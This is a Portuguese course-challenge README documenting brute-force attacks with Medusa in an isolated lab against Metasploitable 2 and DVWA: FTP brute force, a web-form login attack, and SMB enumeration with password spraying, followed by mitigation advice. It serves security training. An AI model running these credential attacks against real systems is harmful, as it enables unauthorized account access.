# Desafio DIO — Força bruta com Medusa (estudo e mitigação)

Repositório do desafio prático de segurança da DIO. A ideia aqui é documentar os cenários de ataque de força bruta com Medusa no Kali Linux (FTP, formulário web no DVWA e password spraying em SMB), junto com as medidas para evitar esse tipo de problema na prática.

Todos os comandos abaixo são referência de estudo para ambiente de laboratório isolado (VMs em rede *Host-Only* no VirtualBox). Nenhum teste deve ser feito fora de um ambiente autorizado.

## Arquitetura do lab

```mermaid
flowchart LR
    A[Kali Linux<br/>Medusa / Nmap] -->|Rede Host-Only| B[Alvo de Lab<br/>Metasploitable 2 / DVWA]
    B --> C["Serviços:<br/>FTP 21 | HTTP 80 | SMB 445"]
```

## Ambiente do laboratório

- **Atacante:** Kali Linux com `nmap`, `medusa` e `enum4linux` / `smbclient`.
- **Alvo:** Metasploitable 2 (incluindo DVWA) configurado em rede interna (*Host-Only*) no VirtualBox.
- **Reconhecimento inicial:**

```bash
nmap -sV -p 21,80,445 <IP_ALVO>
```

## Wordlists utilizadas

- [`wordlists/users.txt`](wordlists/users.txt) — lista simples de usuários comuns de laboratório (`msfadmin`, `admin`, `user`, etc.).
- [`wordlists/passwords.txt`](wordlists/passwords.txt) — lista de senhas fracas/padrão para validação em ambiente controlado.

## Cenários simulados com Medusa

### 1. Força bruta em FTP (porta 21)

```bash
medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

- **Validação:** testar o login encontrado com `ftp <IP_ALVO>`.

### 2. Automação em formulário web no DVWA (porta 80)

```bash
medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login"
```

- **Observação:** ajuste o caminho (`/dvwa/login.php`) e o sinal de erro (`DENY-SIGNAL`) conforme a versão do DVWA e o nível de segurança (*Low*).

### 3. Password spraying em SMB com enumeração de usuários (porta 445)

1. Enumeração prévia de usuários:

```bash
enum4linux -U <IP_ALVO>
```

2. Password spraying (uma senha comum testada contra vários usuários para evitar bloqueios por tentativa):

```bash
medusa -h <IP_ALVO> -U wordlists/users.txt -p "password" -M smbnt -t 2
```

- **Validação:** listar compartilhamentos com `smbclient -L //<IP_ALVO> -U <USUARIO>`.

## Script auxiliar

O script [`scripts/resumo_log.py`](scripts/resumo_log.py) pode ser usado para resumir saídas/logs de execução do laboratório.

## Recomendações de mitigação

- **Políticas de senha fortes e únicas:** evitar senhas padrão e exigir complexidade/comprimento adequados.
- **Bloqueio de conta e *rate limiting*:** limitar tentativas consecutivas de login (ex.: `fail2ban`, bloqueio temporário por IP/usuário).
- **Autenticação multifator (MFA):** impedir que apenas usuário e senha garantam acesso.
- **Redução da superfície de ataque:** desabilitar serviços legados ou desnecessários (como FTP sem criptografia e SMBv1) e restringir acesso por firewall/rede.
- **Monitoramento e alertas:** centralizar logs de autenticação para detectar picos de falhas e padrões de *password spraying*.

## Estrutura do repositório

```text
.
├── README.md
├── scripts/
│   └── resumo_log.py
└── wordlists/
    ├── passwords.txt
    └── users.txt
```